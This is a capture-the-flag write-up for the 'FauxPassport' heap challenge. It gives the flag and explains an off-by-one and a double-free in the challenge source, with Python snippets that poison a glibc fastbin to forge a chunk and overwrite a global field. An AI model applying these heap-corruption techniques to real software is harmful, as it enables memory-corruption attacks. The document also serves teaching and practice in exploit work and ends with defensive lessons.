# 10 — FauxPassport (Pwn / Heap, Hard)

**Flag:** `shellmates{0ff_by_0n3_s1gn4tur3_f0rg3d_th3_st4mp}`

> A heap challenge. We use **fastbin dup** (double-free) plus an **off-by-one** in the name field to forge a fake chunk overlapping the global `passport` structure, then write `0x1337` into `passport.cleared` and cross the border.

---

## 1. The challenge

Source: `challenges/fauxpassport_main.c`. A menu lets you:
1. Sign passport (write up to 9 bytes into `passport.name[8]` — an **off-by-one**)
2. Show passport
3. Declare bag (`malloc(size)` + `read` into it, size ≤ 0x70)
4. Drop bag (`free`) — **no nulling of the pointer** → double-free possible
5. Cross border — prints the flag only if `passport.cleared == 0x1337`

The global structure:

```c
struct {
    char name[8];
    unsigned long stamp;
    char destination[8];
    unsigned long cleared;   // must become 0x1337
} __attribute__((aligned(16))) passport;
```

The off-by-one is here:

```c
for (int i = 0; i <= 8; i++)          // writes indices 0..8 = 9 bytes!
    read(0, &passport.name[i], 1);    // name is only 8 bytes
```

Byte index 8 overflows into `passport.stamp` (the low byte of the stamp).

## 2. The idea (explain it like a kid)

Think of `malloc` chunks as boxes in a warehouse, and `free` puts a box back on a "recycling pile" (fastbin). Because the program forgets to erase its pointer when it frees a bag, we can put the **same box on the pile twice** (double-free). That corruption lets us trick `malloc` into giving us a box at a **fake address we choose** — right on top of the `passport` structure.

Then we simply "declare a bag" there and write `0x1337` into the `cleared` field, like forging a stamp on a passport. The off-by-one in the name field is a bonus primitive that can tweak the fake chunk's size byte.

## 3. The exploit steps

### Step 1 — Set up a fake chunk inside `passport`

We aim a fake fastbin chunk at `0x602120` (inside the global `passport` area). At that address we need a valid size field (`0x41` etc.) so glibc accepts it. The off-by-one name write (`b'A'*8 + b'\x41'`) writes `0x41` as the low byte of `stamp`, which serves as the fake chunk's size.

### Step 2 — Double-free to poison the fastbin

```python
declare(io, 0, 0x38, b'a'*0x38)   # request -> chunk size 0x40
declare(io, 1, 0x38, b'b'*0x38)
drop(io, 0)
drop(io, 1)
drop(io, 0)                       # double-free of chunk 0
```

Now the fastbin free list has a cycle: `0 → 1 → 0 → ...`.

### Step 3 — Malloc the fake address

```python
declare(io, 2, 0x38, p64(0x602120) + b'c'*(0x38-8))  # fd now points to fake chunk
declare(io, 3, 0x38, b'd'*0x38)
declare(io, 4, 0x38, b'e'*0x38)
declare(io, 5, 0x38, b'Z'*8 + p64(0x1337))            # lands on passport → write cleared
```

The fifth allocation returns our fake chunk at `0x602120`. Writing `b'Z'*8 + p64(0x1337)` places `0x1337` into `passport.cleared`.

### Step 4 — Cross the border

```python
io.send(b'5\n')   # cross border → flag
```

## 4. Full exploit

The complete remote script is `scripts/fauxpassport_solve.py`. It connects, signs the passport (off-by-one), performs the double-free, forges the chunk, writes `0x1337`, and calls option 5.

## 5. Under the hood

- **Fastbin dup**: `free()` in glibc pushes a chunk onto a singly-linked LIFO list via its `fd` pointer. Freeing the same chunk twice makes the list contain a loop; the next two `malloc`s return the same chunk, and the write to `fd` on the second allocation controls the next returned pointer.
- **Fake chunk requirements**: glibc checks the chunk's size field belongs to the right fastbin size class. The off-by-one lets us write a valid `0x41` size byte at the right spot in `passport`.
- **No pointer clearing** after `free` is what allows the double-free in the first place (a use-after-free/double-free bug).

## 6. Complete workflow

1. Read source; find `free` without `ptr=NULL` (double-free) and the `i <= 8` off-by-one.
2. Locate the target field (`cleared`) and set a fake chunk address over it.
3. Use the off-by-one name write to set up a valid fake chunk size byte.
4. Trigger double-free to poison the fastbin free list.
5. Allocate twice to make glibc return the fake address.
6. Write `0x1337` into `cleared`, then call `cross_border()`.

## 7. Lesson learned

- Always set pointers to `NULL` after `free()`; never double-free.
- Off-by-one writes can corrupt adjacent fields/chunk headers.
- Fastbin free lists are attacker-controlled once you can double-free — a classic route to arbitrary writes.
- Compile with modern glibc protections and use safe allocation wrappers.
